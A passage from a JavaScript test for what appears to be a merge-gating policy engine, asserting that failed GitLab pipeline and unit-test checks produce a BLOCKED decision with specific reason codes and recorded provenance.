    facts: { ...facts, checks: lab.checks, source: 'gitlab' },
  });
  assert.equal(decision.outcome, BLOCKED);
  assert.deepEqual(
    decision.reasons.map((r) => [r.code, r.message]),
    [
      ['check-not-green', 'required check pipeline is completed/failure'],
      ['check-failed', 'check unit tests ended failure'],
      ['check-failed', 'check pipeline ended failure'],
    ]
  );
  assert.equal(decision.provenance.factsSource, 'gitlab');
});
